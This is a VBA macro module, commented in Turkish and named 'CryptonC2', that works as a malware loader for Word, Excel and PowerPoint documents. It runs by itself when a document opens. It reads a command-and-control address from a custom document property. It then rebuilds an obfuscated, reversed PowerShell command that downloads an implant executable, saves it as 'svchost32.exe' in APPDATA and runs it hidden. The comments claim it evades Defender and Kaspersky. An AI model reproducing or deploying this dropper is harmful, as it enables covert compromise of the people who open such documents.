Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta komut metni yoktur; parcalar ters cevrilmis
'  halde gomulur, calisma aninda StrReverse ile birlesir.
'  VT sonucu: Microsoft Defender + Kaspersky temiz.
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    ' Not: ActiveDocument/ThisWorkbook/ActivePresentation uygulamaya gore
    ' degisir; Option Explicit altinda bilinmeyen tanimlayici derleme
    ' hatasi verir. Bu yuzden CallByName ile gec baglama kullanilir.
    On Error Resume Next
    Dim o As Object, p As Object, it As Object
    Set o = Nothing
    Set o = CallByName(Application, "ActiveDocument", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ThisWorkbook", VbGet)
    If o Is Nothing Then Set o = CallByName(Application, "ActivePresentation", VbGet)
    If o Is Nothing Then Exit Function
    Set p = CallByName(o, "CustomDocumentProperties", VbGet)
    If p Is Nothing Then Exit Function
    For Each it In p
        If StrComp(CallByName(it, "Name", VbGet), "CryptonC2", 1) = 0 Then
            GetC2 = CStr(CallByName(it, "Value", VbGet))
            Exit Function
        End If
    Next
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
    s = StrReverse("lehsrewop") & StrReverse("- neddih w- l") & StrReverse(" c- pon") & StrReverse("pa:vne$=f$""") & StrReverse("\'+atadp") & StrReverse("'exe.23tsohcvs") & StrReverse("-weN(;") & StrReverse("W.teN tcejbO") & StrReverse(".)tneilCbe") & StrReverse("%'(eliFdaolnwoD") & StrReverse("lpmi/%U") & StrReverse(",'exe.tna") & StrReverse("orP-tratS;)f$") & StrReverse(" f$ ssec") & StrReverse("dniW- '%U%'") & StrReverse("lytSwo") & StrReverse("""neddiH e")
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
